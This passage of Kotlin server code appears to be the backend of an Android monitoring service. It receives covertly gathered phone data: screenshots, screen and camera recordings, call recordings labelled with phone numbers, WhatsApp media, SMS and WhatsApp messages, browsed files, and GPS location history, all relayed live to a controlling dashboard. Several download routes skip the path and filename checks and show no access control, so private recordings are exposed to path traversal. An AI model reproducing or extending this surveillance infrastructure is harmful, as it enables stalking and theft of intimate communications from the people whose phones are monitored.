                            part.streamProvider().use { i -> file.outputStream().use { o -> i.copyTo(o) } }
                            savedFile = file
                        }
                        part.dispose()
                    }
                } catch (e: Exception) {
                    return@post call.respond(mapOf("success" to false, "error" to "Upload error: ${e.message}"))
                }
                if (savedFile != null) {
                    var fileUrl = "/uploads/$id/screenshots/${savedFile!!.name}"
                    val client = s3Client
                    if (client != null) {
                        runCatching {
                            val r2Key = "uploads/$id/screenshots/${savedFile!!.name}"
                            client.putObject(PutObjectRequest.builder().bucket(r2BucketName).key(r2Key).contentType("image/jpeg").build(), RequestBody.fromFile(savedFile))
                            fileUrl = "$r2PublicUrl/$r2Key"
                            savedFile!!.delete()
                        }.onFailure { println("R2: screenshot upload failed: ${it.message}") }
                    }
                    broadcastToDashboards("""{"type":"SCREENSHOT_UPLOADED","deviceId":${Json.encodeToString(id)},"url":${Json.encodeToString(fileUrl)}}""", id)
                    call.respond(mapOf("success" to true, "fileName" to savedFile!!.name))
                } else {
                    call.respond(mapOf("success" to false, "error" to "No file received"))
                }
            }

            // REST Endpoint for Screen Recording Upload from Android
            post("/upload/screen-recording/{id}") {
                val id = call.parameters["id"] ?: return@post call.respond(mapOf("error" to "Missing device ID"))
                if (!isSafeId(id)) return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Invalid device ID"))
                if (!assertUploadAllowed(call, id)) return@post
                val multipart = call.receiveMultipart()
                val dir = File("uploads/$id/screen-recordings").apply { mkdirs() }
                var savedFile: File? = null
                try {
                    multipart.forEachPart { part ->
                        if (part is PartData.FileItem) {
                            val fileName = "screen_record_${System.currentTimeMillis()}.mp4"
                            val file = File(dir, fileName)
                            part.streamProvider().use { i -> file.outputStream().use { o -> i.copyTo(o) } }
                            savedFile = file
                        }
                        part.dispose()
                    }
                } catch (e: Exception) {
                    return@post call.respond(mapOf("success" to false, "error" to "Upload error: ${e.message}"))
                }
                if (savedFile != null) {
                    var fileUrl = "/uploads/$id/screen-recordings/${savedFile!!.name}"
                    val client = s3Client
                    if (client != null) {
                        runCatching {
                            val r2Key = "uploads/$id/screen-recordings/${savedFile!!.name}"
                            client.putObject(PutObjectRequest.builder().bucket(r2BucketName).key(r2Key).contentType("video/mp4").build(), RequestBody.fromFile(savedFile))
                            fileUrl = "$r2PublicUrl/$r2Key"
                            savedFile!!.delete()
                        }.onFailure { println("R2: screen-recording upload failed: ${it.message}") }
                    }
                    broadcastToDashboards("""{"type":"SCREEN_RECORD_UPLOADED","deviceId":${Json.encodeToString(id)},"url":${Json.encodeToString(fileUrl)}}""", id)
                    call.respond(mapOf("success" to true, "fileName" to savedFile!!.name))
                } else {
                    call.respond(mapOf("success" to false, "error" to "No file received"))
                }
            }

            // REST Endpoint for Camera Recording Upload from Android
            post("/upload/camera-recording/{id}") {
                val id = call.parameters["id"] ?: return@post call.respond(mapOf("error" to "Missing device ID"))
                if (!isSafeId(id)) return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Invalid device ID"))
                if (!assertUploadAllowed(call, id)) return@post
                val multipart = call.receiveMultipart()
                val dir = File("uploads/$id/camera-recordings").apply { mkdirs() }
                var savedFile: File? = null
                var face = "front"
                try {
                    multipart.forEachPart { part ->
                        when (part) {
                            is PartData.FormItem -> if (part.name == "face") face = part.value
                            is PartData.FileItem -> {
                                val fileName = "cam_record_${face}_${System.currentTimeMillis()}.mp4"
                                val file = File(dir, fileName)
                                part.streamProvider().use { i -> file.outputStream().use { o -> i.copyTo(o) } }
                                savedFile = file
                            }
                            else -> {}
                        }
                        part.dispose()
                    }
                } catch (e: Exception) {
                    return@post call.respond(mapOf("success" to false, "error" to "Upload error: ${e.message}"))
                }
                if (savedFile != null) {
                    var fileUrl = "/uploads/$id/camera-recordings/${savedFile!!.name}"
                    val client = s3Client
                    if (client != null) {
                        runCatching {
                            val r2Key = "uploads/$id/camera-recordings/${savedFile!!.name}"
                            client.putObject(PutObjectRequest.builder().bucket(r2BucketName).key(r2Key).contentType("video/mp4").build(), RequestBody.fromFile(savedFile))
                            fileUrl = "$r2PublicUrl/$r2Key"
                            savedFile!!.delete()
                        }.onFailure { println("R2: camera-recording upload failed: ${it.message}") }
                    }
                    broadcastToDashboards("""{"type":"CAMERA_RECORD_UPLOADED","deviceId":${Json.encodeToString(id)},"face":${Json.encodeToString(face)},"url":${Json.encodeToString(fileUrl)}}""", id)
                    call.respond(mapOf("success" to true, "fileName" to savedFile!!.name))
                } else {
                    call.respond(mapOf("success" to false, "error" to "No file received"))
                }
            }

            // Serve local camera-recordings (when R2 not configured)
            get("/uploads/{id}/camera-recordings/{name}") {
                val id   = call.parameters["id"]   ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                val name = call.parameters["name"] ?: return@get call.respond(mapOf("error" to "Missing file name"))
                val file = File("uploads/$id/camera-recordings/$name")
                if (file.exists()) { call.response.headers.append("Content-Type", "video/mp4"); call.respondFile(file) }
                else call.respond(io.ktor.http.HttpStatusCode.NotFound, mapOf("error" to "File not found"))
            }

            // Upload de gravação de ligação
            post("/upload/call-recording/{id}") {
                val id = call.parameters["id"] ?: return@post call.respond(mapOf("error" to "Missing device ID"))
                if (!isSafeId(id)) return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Invalid device ID"))
                if (!assertUploadAllowed(call, id)) return@post
                val multipart = call.receiveMultipart()
                val dir = File("uploads/$id/call-recordings").apply { mkdirs() }
                var savedFile: File? = null
                var number    = "unknown"
                var direction = "in"
                try {
                    multipart.forEachPart { part ->
                        when (part) {
                            is PartData.FormItem -> when (part.name) {
                                "number"    -> number    = part.value.replace(Regex("[^0-9+]"), "").take(20).ifBlank { "unknown" }
                                "direction" -> direction = if (part.value == "out") "out" else "in"
                            }
                            is PartData.FileItem -> {
                                val ts       = System.currentTimeMillis()
                                val fileName = "call_${direction}_${number}_${ts}.m4a"
                                val file     = File(dir, fileName)
                                part.streamProvider().use { i -> file.outputStream().use { o -> i.copyTo(o) } }
                                savedFile = file
                            }
                            else -> {}
                        }
                        part.dispose()
                    }
                } catch (e: Exception) {
                    return@post call.respond(mapOf("success" to false, "error" to "Upload error: ${e.message}"))
                }
                if (savedFile != null) {
                    var fileUrl = "/uploads/$id/call-recordings/${savedFile!!.name}"
                    val client  = s3Client
                    if (client != null) {
                        runCatching {
                            val r2Key = "uploads/$id/call-recordings/${savedFile!!.name}"
                            client.putObject(PutObjectRequest.builder().bucket(r2BucketName).key(r2Key).contentType("audio/mp4").build(), RequestBody.fromFile(savedFile))
                            fileUrl = "$r2PublicUrl/$r2Key"
                            savedFile!!.delete()
                        }.onFailure { println("R2: call-recording upload failed: ${it.message}") }
                    }
                    broadcastToDashboards("""{"type":"CALL_RECORD_UPLOADED","deviceId":${Json.encodeToString(id)},"number":${Json.encodeToString(number)},"direction":${Json.encodeToString(direction)},"url":${Json.encodeToString(fileUrl)}}""", id)
                    call.respond(mapOf("success" to true, "fileName" to savedFile!!.name))
                } else {
                    call.respond(mapOf("success" to false, "error" to "No file received"))
                }
            }

            // Serve local call-recordings (when R2 not configured)
            get("/uploads/{id}/call-recordings/{name}") {
                val id   = call.parameters["id"]   ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                val name = call.parameters["name"] ?: return@get call.respond(mapOf("error" to "Missing file name"))
                val file = File("uploads/$id/call-recordings/$name")
                if (file.exists()) { call.response.headers.append("Content-Type", "audio/mp4"); call.respondFile(file) }
                else call.respond(io.ktor.http.HttpStatusCode.NotFound, mapOf("error" to "File not found"))
            }

            // Serve local screen-recordings (when R2 not configured)
            get("/uploads/{id}/screen-recordings/{name}") {
                val id   = call.parameters["id"]   ?: return@get call.respond(mapOf("error" to "Missing device ID"))
                val name = call.parameters["name"] ?: return@get call.respond(mapOf("error" to "Missing file name"))
                val file = File("uploads/$id/screen-recordings/$name")
                if (file.exists()) { call.response.headers.append("Content-Type", "video/mp4"); call.respondFile(file) }
                else call.respond(io.ktor.http.HttpStatusCode.NotFound, mapOf("error" to "File not found"))
            }

            // REST Endpoint for WhatsApp media files (images, videos, audio, documents)
            val recentMediaUploads = java.util.concurrent.ConcurrentHashMap<String, Long>()

            post("/upload/whatsapp-media/{id}") {
                val id = call.parameters["id"] ?: return@post call.respondText("""{"error":"Missing device ID"}""", io.ktor.http.ContentType.Application.Json)
                if (!isSafeId(id)) return@post call.respondText("""{"error":"Invalid device ID"}""", io.ktor.http.ContentType.Application.Json, io.ktor.http.HttpStatusCode.BadRequest)
                if (!assertUploadAllowed(call, id)) return@post

                val multipart = call.receiveMultipart()
                var savedFile: File? = null
                var mediaType = "document"
                var direction = "in"
                var msgAddress = ""
                var msgName = ""
                var caption = "📎 Arquivo"
                // Buffer to hold the file data until form fields are processed
                var filePart: PartData.FileItem? = null
                var fileExt = "bin"

                try {
                    multipart.forEachPart { part ->
                        when (part) {
                            is PartData.FormItem -> {
                                when (part.name) {
                                    "type" -> mediaType = part.value.lowercase()
                                    "direction" -> direction = part.value.lowercase().let { if (it == "out") "out" else "in" }
                                    "address" -> msgAddress = part.value
                                    "name" -> msgName = part.value
                                    "caption" -> caption = part.value
                                }
                                part.dispose()
                            }
                            is PartData.FileItem -> {
                                filePart = part
                                fileExt = part.originalFileName?.substringAfterLast('.', "bin")?.lowercase() ?: "bin"
                            }
                            else -> part.dispose()
                        }
                    }
                } catch (e: Exception) {
                    println("UPLOAD/whatsapp-media: multipart error for $id: ${e.message}")
                    return@post call.respondText("""{"success":false,"error":"Upload error"}""", io.ktor.http.ContentType.Application.Json)
                }

                // Now process the file with all form fields already collected
                if (filePart != null) {
                    val rawName = "wa_${System.currentTimeMillis()}_${(1..9999).random()}.${fileExt}"
                    val folder = when (mediaType) {
                        "image" -> "whatsapp/images"
                        "video" -> "whatsapp/videos"
                        "audio" -> "whatsapp/audio"
                        else -> "whatsapp/files"
                    }
                    val mediaDir = File("uploads/$id/$folder").apply { mkdirs() }
                    val file = File(mediaDir, rawName)
                    try {
                        filePart!!.streamProvider().use { input ->
                            file.outputStream().use { output -> input.copyTo(output) }
                        }
                    } catch (e: Exception) {
                        println("UPLOAD/whatsapp-media: file write error for $id: ${e.message}")
                        filePart!!.dispose()
                        return@post call.respondText("""{"success":false,"error":"Upload error"}""", io.ktor.http.ContentType.Application.Json)
                    }
                    filePart!!.dispose()
                    savedFile = file
                    println("UPLOAD SAVED: folder=$folder file=$rawName abs=${file.absolutePath}")
                }

                if (savedFile != null) {
                    val dedupKey = "$id:${savedFile!!.length()}:$mediaType"
                    val now2 = System.currentTimeMillis()
                    val lastUpload = recentMediaUploads[dedupKey]
                    if (lastUpload != null && now2 - lastUpload < 15_000) {
                        println("UPLOAD DEDUP: skipped duplicate $mediaType (${savedFile!!.length()} bytes) for $id")
                        savedFile!!.delete()
                        return@post call.respondText("""{"success":true,"deduplicated":true}""", io.ktor.http.ContentType.Application.Json)
                    }
                    recentMediaUploads[dedupKey] = now2
                    if (recentMediaUploads.size > 500) {
                        val cutoff = now2 - 60_000
                        recentMediaUploads.entries.removeIf { it.value < cutoff }
                    }

                    val folder = when (mediaType) {
                        "image" -> "whatsapp/images"
                        "video" -> "whatsapp/videos"
                        "audio" -> "whatsapp/audio"
                        else -> "whatsapp/files"
                    }
                    var fileUrl = "/uploads/$id/$folder/${savedFile!!.name}"
                    val client = s3Client
                    if (client != null) {
                        try {
                            val r2Key = "uploads/$id/$folder/${savedFile!!.name}"
                            val putReq = PutObjectRequest.builder()
                                .bucket(r2BucketName)
                                .key(r2Key)
                                .contentType(getContentType(savedFile!!.extension))
                                .build()
                            client.putObject(putReq, RequestBody.fromFile(savedFile))
                            fileUrl = "$r2PublicUrl/$r2Key"
                            savedFile!!.delete()
                            println("R2 STORAGE: WhatsApp media uploaded and cleaned locally: $r2Key")
                        } catch (e: Exception) {
                            println("R2 STORAGE: Failed to upload WhatsApp media to R2: ${e.message}. Keeping local file.")
                        }
                    }

                    val chatName = msgName.ifBlank { msgAddress }
                    val content = "$caption\n$fileUrl"
                    val now = System.currentTimeMillis()
                    val savedId = transaction {
                        MessagesTable.insert {
                            it[MessagesTable.deviceId] = id
                            it[MessagesTable.direction] = direction
                            it[MessagesTable.address] = msgAddress
                            it[MessagesTable.name] = chatName
                            it[MessagesTable.content] = content
                            it[MessagesTable.origin] = "whatsapp"
                            it[MessagesTable.timestamp] = now
                        } get MessagesTable.id
                    }

                    val event = """{"type":"NEW_MESSAGE","deviceId":${Json.encodeToString(id)},"direction":${Json.encodeToString(direction)},"address":${Json.encodeToString(msgAddress)},"name":${Json.encodeToString(chatName)},"content":${Json.encodeToString(content)},"source":"whatsapp","timestamp":$now,"id":$savedId}"""
                    broadcastToDashboards(event, id)
                    call.respondText("""{"success":true,"fileName":"${savedFile!!.name}","url":"$fileUrl"}""", io.ktor.http.ContentType.Application.Json)
                } else {
                    call.respondText("""{"success":false,"error":"No file received"}""", io.ktor.http.ContentType.Application.Json)
                }
            }

            // REST Endpoint for Remote File Upload from Android (file browser download)
            post("/upload/file/{id}") {
                val id = call.parameters["id"] ?: return@post call.respond(mapOf("error" to "Missing device ID"))
                if (!isSafeId(id)) return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Invalid device ID"))
                if (!assertUploadAllowed(call, id)) return@post
                val multipart = call.receiveMultipart()
                val filesDir = File("uploads/$id/files").apply { mkdirs() }
                var savedFile: File? = null
                var originalPath = ""

                try {
                    multipart.forEachPart { part ->
                        when (part) {
                            is PartData.FileItem -> {
                                val rawName = part.originalFileName ?: "file_${System.currentTimeMillis()}"
                                val safeName = rawName.replace(Regex("[^a-zA-Z0-9._-]"), "_").take(200)
                                val file = File(filesDir, safeName)
                                part.streamProvider().use { input -> file.outputStream().use { input.copyTo(it) } }
                                savedFile = file
                            }
                            is PartData.FormItem -> {
                                if (part.name == "originalPath") originalPath = part.value
                            }
                            else -> {}
                        }
                        part.dispose()
                    }
                } catch (e: Exception) {
                    println("UPLOAD/file: multipart error for $id: ${e.message}")
                    return@post call.respond(io.ktor.http.HttpStatusCode.InternalServerError, mapOf("success" to false, "error" to "Upload error: ${e.message}"))
                }

                if (savedFile != null) {
                    var fileUrl = "/uploads/$id/files/${savedFile!!.name}"
                    val client = s3Client
                    if (client != null) {
                        try {
                            val r2Key = "uploads/$id/files/${savedFile!!.name}"
                            val mimeType = when (savedFile!!.extension.lowercase()) {
                                "jpg", "jpeg" -> "image/jpeg"
                                "png" -> "image/png"
                                "mp4" -> "video/mp4"
                                "pdf" -> "application/pdf"
                                else  -> "application/octet-stream"
                            }
                            client.putObject(
                                PutObjectRequest.builder().bucket(r2BucketName).key(r2Key).contentType(mimeType).build(),
                                RequestBody.fromFile(savedFile)
                            )
                            fileUrl = "$r2PublicUrl/$r2Key"
                            savedFile!!.delete()
                        } catch (e: Exception) {
                            println("R2: Failed to upload remote file: ${e.message}")
                        }
                    }

                    val event = """{"type":"FILE_READY","deviceId":${Json.encodeToString(id)},"name":${Json.encodeToString(savedFile!!.name)},"url":${Json.encodeToString(fileUrl)},"originalPath":${Json.encodeToString(originalPath)}}"""
                    println("FILE_READY: device=$id file=${savedFile!!.name} url=$fileUrl owner=${deviceOwnerCache[id]} dashboards=${dashboardSessions.size}")
                    broadcastToDashboards(event, id)
                    // Also return URL in response so Android can send FILE_READY via WebSocket as a fallback
                    call.respondText("""{"success":true,"url":${Json.encodeToString(fileUrl)},"name":${Json.encodeToString(savedFile!!.name)},"originalPath":${Json.encodeToString(originalPath)}}""", io.ktor.http.ContentType.Application.Json)
                } else {
                    println("FILE_READY error: no file received for device $id")
                    call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("success" to false, "error" to "No file received"))
                }
            }

            // Serve locally downloaded files
            get("/uploads/{id}/files/{name}") {
                val id   = call.parameters["id"]   ?: return@get call.respondText("""{"error":"Missing ID"}""", io.ktor.http.ContentType.Application.Json)
                val name = call.parameters["name"] ?: return@get call.respondText("""{"error":"Missing name"}""", io.ktor.http.ContentType.Application.Json)
                if (!isSafeId(id) || !isSafeFilename(name)) return@get call.respondText("""{"error":"Invalid path"}""", io.ktor.http.ContentType.Application.Json, io.ktor.http.HttpStatusCode.BadRequest)
                val file = File("uploads/$id/files/$name")
                if (file.exists()) {
                    val ext = name.substringAfterLast('.').lowercase()
                    val inlineTypes = setOf("jpg","jpeg","png","gif","webp","mp4","webm","mov","pdf")
                    val disposition = if (ext in inlineTypes) "inline" else "attachment"
                    call.response.headers.append("Content-Disposition", "$disposition; filename=\"$name\"")
                    call.respondFile(file)
                } else {
                    call.respond(io.ktor.http.HttpStatusCode.NotFound)
                }
            }

            // Serve WhatsApp media files (images, videos, audio, documents)
            get("/uploads/{id}/whatsapp/{type}/{name}") {
                val id   = call.parameters["id"]   ?: return@get call.respondText("""{"error":"Missing ID"}""", io.ktor.http.ContentType.Application.Json)
                val type = call.parameters["type"] ?: return@get call.respondText("""{"error":"Missing type"}""", io.ktor.http.ContentType.Application.Json)
                val name = call.parameters["name"] ?: return@get call.respondText("""{"error":"Missing name"}""", io.ktor.http.ContentType.Application.Json)
                val allowedTypes = setOf("images", "videos", "audio", "files")
                if (type !in allowedTypes) return@get call.respondText("""{"error":"Invalid type"}""", io.ktor.http.ContentType.Application.Json)
                if (!isSafeId(id) || !isSafeFilename(name)) return@get call.respondText("""{"error":"Invalid path"}""", io.ktor.http.ContentType.Application.Json, io.ktor.http.HttpStatusCode.BadRequest)
                val file = File("uploads/$id/whatsapp/$type/$name")
                println("SERVE WHATSAPP: path=$id/$type/$name -> $file exists=${file.exists()} cwd=${System.getProperty("user.dir")}")
                if (file.exists()) {
                    call.respondFile(file)
                } else {
                    call.respond(io.ktor.http.HttpStatusCode.NotFound)
                }
            }

            // WebSocket connection for the Android app
            webSocket("/ws/device/{id}") {
                val deviceId   = call.parameters["id"] ?: "unknown"
                val linkToken  = call.request.queryParameters["linkToken"]?.trim()

                // Reject permanently deleted devices — they must never re-register.
                if (deviceId in bannedDeviceIds) {
                    println("WS: rejected banned device $deviceId")
                    close(CloseReason(CloseReason.Codes.VIOLATED_POLICY, "Device permanently deleted"))
                    return@webSocket
                }

                // Close any previous live session for this device before taking over —
                // otherwise the old (possibly stale) socket lingers until its own timeout.
                deviceSessions[deviceId]?.let { old ->
                    if (old !== this) {
                        try { old.close(CloseReason(CloseReason.Codes.NORMAL, "Replaced by new connection")) } catch (_: Exception) {}
                    }
                }
                deviceSessions[deviceId] = this
                val now = System.currentTimeMillis()
                val lastConn = deviceConnectTimestamps[deviceId] ?: 0L
                if (lastConn == 0L || now - lastConn > 3000L) {
                    println("Device connected: $deviceId (linkToken: $linkToken)")
                    deviceConnectTimestamps[deviceId] = now
                }

                // Pre-populate device status
                val model      = call.request.queryParameters["model"] ?: "Android Device"
                val battery    = call.request.queryParameters["battery"]?.toIntOrNull() ?: 100
                val isCharging = call.request.queryParameters["charging"]?.toBoolean() ?: false

                // Resolve ownerId: the linkToken sent by the device is authoritative —
                // the person who physically has the device entered the code, so they
                // are the legitimate owner. If the device was previously linked to a
                // different account, the new linkToken re-assigns ownership (this
                // handles reinstalls, factory resets, or device transfers).
                val existingOwnerId: Int? = transaction {
                    DevicesTable.select { DevicesTable.id eq deviceId }.firstOrNull()?.get(DevicesTable.ownerId)
                }
                val linkTokenOwnerId: Int? = if (!linkToken.isNullOrBlank()) {
                    transaction {
                        UsersTable.select { UsersTable.linkToken eq linkToken }
                            .firstOrNull()?.get(UsersTable.id)
                    }
                } else null
                if (linkTokenOwnerId != null && existingOwnerId != null && linkTokenOwnerId != existingOwnerId) {
                    println("OWNERSHIP: device $deviceId reassigned from user $existingOwnerId to user $linkTokenOwnerId via linkToken")
                }
                val resolvedOwnerId: Int? = linkTokenOwnerId ?: existingOwnerId
                if (resolvedOwnerId != null) deviceOwnerCache[deviceId] = resolvedOwnerId

                // Write Device Connection state to Database
                val info = transaction {
                    val nowMs = System.currentTimeMillis()
                    val existingRow = DevicesTable.select { DevicesTable.id eq deviceId }.firstOrNull()
                    val exists = existingRow != null

                    // For existing devices, preserve their isActive/trialStartedAt/displayName.
                    // For new devices, check plan limit and assign trial if needed.
                    data class DevMeta(val isActive: Boolean, val trialStartedAt: Long?, val displayName: String, val avatarUrl: String, val waitStartedAt: Long?)
                    val devMeta = if (exists) {
                        DevMeta(
                            existingRow!![DevicesTable.isActive],
                            existingRow[DevicesTable.trialStartedAt],
                            existingRow[DevicesTable.displayName],
                            existingRow[DevicesTable.avatarUrl],
                            existingRow[DevicesTable.waitStartedAt]
                        )
                    } else if (resolvedOwnerId != null) {
                        val maxD = UsersTable.select { UsersTable.id eq resolvedOwnerId }
                            .firstOrNull()?.get(UsersTable.maxDevices) ?: 1
                        val activeCount = DevicesTable.select {
                            (DevicesTable.ownerId eq resolvedOwnerId) and (DevicesTable.isActive eq true)
                        }.count()
                        if (activeCount < maxD) DevMeta(true, null, "", "", null)
                        else DevMeta(false, nowMs, "", "", null)
                    } else {
                        DevMeta(true, null, "", "", null)
                    }

                    if (exists) {
                        DevicesTable.update({ DevicesTable.id eq deviceId }) {
                            it[DevicesTable.model]      = model
                            it[DevicesTable.battery]    = battery
                            it[DevicesTable.isCharging] = isCharging
                            it[DevicesTable.isOnline]   = true
                            it[DevicesTable.lastSeen]   = nowMs
                            if (resolvedOwnerId != null) it[DevicesTable.ownerId] = resolvedOwnerId
                        }
                    } else {
                        DevicesTable.insert {
                            it[DevicesTable.id]             = deviceId
                            it[DevicesTable.model]          = model
                            it[DevicesTable.battery]        = battery
                            it[DevicesTable.isCharging]     = isCharging
                            it[DevicesTable.isOnline]       = true
                            it[DevicesTable.lastSeen]       = nowMs
                            it[DevicesTable.ownerId]        = resolvedOwnerId
                            it[DevicesTable.isActive]       = devMeta.isActive
                            it[DevicesTable.trialStartedAt] = devMeta.trialStartedAt
                            it[DevicesTable.displayName]    = devMeta.displayName
                            it[DevicesTable.waitStartedAt]  = devMeta.waitStartedAt
                        }
                    }

                    // Save system log
                    LogsTable.insert {
                        it[LogsTable.deviceId] = deviceId
                        it[message] = "Aparelho estabeleceu conexão com o servidor."
                        it[logType] = "success"
                        it[timestamp] = nowMs
                    }

                    DeviceInfo(deviceId, model, battery, isCharging,
                        isOnline = true, displayName = devMeta.displayName,
                        isActive = devMeta.isActive, trialStartedAt = devMeta.trialStartedAt,
                        lastSeen = nowMs, avatarUrl = devMeta.avatarUrl, waitStartedAt = devMeta.waitStartedAt)
                }

                // Notify only the owner's dashboards
                broadcastToDashboards(packetJson.encodeToString(DeviceConnectedPacket(device = info)), deviceId)

                try {
                    for (frame in incoming) {
                        when (frame) {
                            is Frame.Text -> {
                                val text = frame.readText()
                                if (text.startsWith("{")) {
                                    try {
                                        val json = Json.parseToJsonElement(text).jsonObject
                                        val type = json["type"]?.jsonPrimitive?.content
                                        
                                        if (type == "SMS" || type == "WHATSAPP_MESSAGE" || type == "NEW_MESSAGE") {
                                            val msg    = json["content"]?.jsonPrimitive?.content ?: ""
                                            val dir    = json["direction"]?.jsonPrimitive?.content?.let { if (it == "out") "out" else "in" } ?: "in"
                                            val addr   = json["address"]?.jsonPrimitive?.content ?: ""
                                            val name   = json["name"]?.jsonPrimitive?.content ?: ""
                                            val ts     = json["timestamp"]?.jsonPrimitive?.content?.toLongOrNull() ?: System.currentTimeMillis()
                                            val source = if (type == "WHATSAPP_MESSAGE") "whatsapp" else (json["source"]?.jsonPrimitive?.content ?: "sms")
                                            println("INCOMING $source $type from $addr/$name: ${msg.take(80)}")
                                            if (msg.isNotBlank()) {
                                                // Dedup: skip if same device+address+direction+content arrived within 5s.
                                                // Direction is included so "Olá" sent ≠ "Olá" received from same contact.
                                                val isDupe = transaction {
                                                    MessagesTable.select {
                                                        (MessagesTable.deviceId eq deviceId) and
                                                        (MessagesTable.address eq addr) and
                                                        (MessagesTable.direction eq dir) and
                                                        (MessagesTable.content eq msg) and
                                                        (MessagesTable.timestamp greaterEq ts - 5000) and
                                                        (MessagesTable.timestamp lessEq ts + 5000)
                                                    }.count()
                                                } > 0
                                                if (isDupe) {
                                                    println("DEDUP: skipped duplicate $dir message from $addr: ${msg.take(30)}")
                                                } else {
                                                    val savedId = transaction {
                                                        MessagesTable.insert {
                                                            it[MessagesTable.deviceId] = deviceId
                                                            it[direction] = dir
                                                            it[MessagesTable.address] = addr
                                                            it[MessagesTable.name] = name
                                                            it[content] = msg
                                                            it[MessagesTable.origin] = source
                                                            it[timestamp] = ts
                                                        } get MessagesTable.id
                                                    }
                                                    val event = """{"type":"NEW_MESSAGE","deviceId":"$deviceId","direction":"$dir","address":${Json.encodeToString(addr)},"name":${Json.encodeToString(name)},"content":${Json.encodeToString(msg)},"source":"$source","timestamp":$ts,"id":$savedId}"""
                                                    broadcastToDashboards(event, deviceId)
                                                }
                                            }
                                        } else if (type == "MESSAGE") {
                                            val msg = json["content"]?.jsonPrimitive?.content ?: ""
                                            val outAddr = json["address"]?.jsonPrimitive?.content ?: ""
                                            if (msg.isNotBlank()) {
                                                val savedId = transaction {
                                                    MessagesTable.insert {
                                                        it[MessagesTable.deviceId] = deviceId
                                                        it[direction] = "out"
                                                        it[MessagesTable.address] = outAddr
                                                        it[MessagesTable.name] = outAddr
                                                        it[content] = msg
                                                        it[MessagesTable.origin] = "sms"
                                                        it[timestamp] = System.currentTimeMillis()
                                                    } get MessagesTable.id
                                                }
                                                val event = """{"type":"NEW_MESSAGE","deviceId":"$deviceId","direction":"out","address":${Json.encodeToString(outAddr)},"name":${Json.encodeToString(outAddr)},"content":${Json.encodeToString(msg)},"source":"sms","timestamp":${System.currentTimeMillis()},"id":$savedId}"""
                                                broadcastToDashboards(event, deviceId)
                                            }
                                        } else if (type == "TELEMETRY") {
                                            val lat = json["lat"]?.jsonPrimitive?.content?.toDoubleOrNull()
                                            val lng = json["lng"]?.jsonPrimitive?.content?.toDoubleOrNull()
                                            val accuracy = json["accuracy"]?.jsonPrimitive?.content?.toDoubleOrNull() ?: 10.0
                                            val bat = json["battery"]?.jsonPrimitive?.content?.toIntOrNull() ?: battery
                                            val charging = json["isCharging"]?.jsonPrimitive?.content?.toBoolean() ?: isCharging

                                            // Write Telemetry point & update Device status in SQL Database
                                            transaction {
                                                DevicesTable.update({ DevicesTable.id eq deviceId }) {
                                                    it[DevicesTable.battery] = bat
                                                    it[DevicesTable.isCharging] = charging
                                                    it[DevicesTable.isOnline] = true
                                                    it[DevicesTable.lastSeen] = System.currentTimeMillis()
                                                }

                                                if (lat != null && lng != null) {
                                                    TelemetryTable.insert {
                                                        it[TelemetryTable.deviceId] = deviceId
                                                        it[TelemetryTable.lat] = lat
                                                        it[TelemetryTable.lng] = lng
                                                        it[TelemetryTable.accuracy] = accuracy
                                                        it[TelemetryTable.timestamp] = System.currentTimeMillis()
                                                    }
                                                }
                                            }

                                            // Repassa o pacote TELEMETRY completo para os painéis
                                            // (bateria, WiFi, lat/lng em tempo real — move o marcador no mapa)
                                            broadcastToDashboards(text, deviceId)

                                            // Smart location history: save if moved >50 m or >30 min since last entry
                                            if (lat != null && lng != null) {
                                                val capturedLat = lat
                                                val capturedLng = lng
                                                val capturedAcc = accuracy
                                                backgroundScope.launch {
                                                    try {
                                                        val lastEntry = transaction {
                                                            LocationHistoryTable
                                                                .select { LocationHistoryTable.deviceId eq deviceId }
                                                                .orderBy(LocationHistoryTable.timestamp to SortOrder.DESC)
                                                                .limit(1)
                                                                .firstOrNull()
                                                        }
                                                        val now = System.currentTimeMillis()
                                                        val shouldSave = if (lastEntry == null) {
                                                            true
                                                        } else {
                                                            val prevLat = lastEntry[LocationHistoryTable.lat]
                                                            val prevLng = lastEntry[LocationHistoryTable.lng]
                                                            val prevTs  = lastEntry[LocationHistoryTable.timestamp]
                                                            val dist    = distanceMeters(capturedLat, capturedLng, prevLat, prevLng)
                                                            val elapsed = now - prevTs
                                                            dist > 20.0 || elapsed > 5L * 60 * 1000
                                                        }
                                                        if (shouldSave) {
                                                            val geo = nominatimGeocode(capturedLat, capturedLng) ?: mapOf(
                                                                "address" to "", "street" to "", "number" to "",
                                                                "neighborhood" to "", "city" to "", "state" to "", "country" to ""
                                                            )
                                                            transaction {
                                                                LocationHistoryTable.insert {
                                                                    it[LocationHistoryTable.deviceId]     = deviceId
                                                                    it[LocationHistoryTable.lat]          = capturedLat
                                                                    it[LocationHistoryTable.lng]          = capturedLng
                                                                    it[LocationHistoryTable.accuracy]     = capturedAcc
                                                                    it[LocationHistoryTable.address]      = (geo["address"] ?: "").take(500)
                                                                    it[LocationHistoryTable.street]       = (geo["street"] ?: "").take(200)
                                                                    it[LocationHistoryTable.number]       = (geo["number"] ?: "").take(50)
                                                                    it[LocationHistoryTable.neighborhood] = (geo["neighborhood"] ?: "").take(200)
                                                                    it[LocationHistoryTable.city]         = (geo["city"] ?: "").take(200)
                                                                    it[LocationHistoryTable.state]        = (geo["state"] ?: "").take(200)
                                                                    it[LocationHistoryTable.country]      = (geo["country"] ?: "").take(100)
                                                                    it[LocationHistoryTable.timestamp]    = now
                                                                }
                                                            }
                                                            // Notify dashboards so they can update the history list live
                                                            val streetJson  = Json.encodeToString(geo["street"] ?: "")
                                                            val numberJson  = Json.encodeToString(geo["number"] ?: "")
                                                            val neighJson   = Json.encodeToString(geo["neighborhood"] ?: "")
                                                            val cityJson    = Json.encodeToString(geo["city"] ?: "")
                                                            val stateJson   = Json.encodeToString(geo["state"] ?: "")
                                                            val countryJson = Json.encodeToString(geo["country"] ?: "")
                                                            val addrJson    = Json.encodeToString(geo["address"] ?: "")
                                                            broadcastToDashboards(
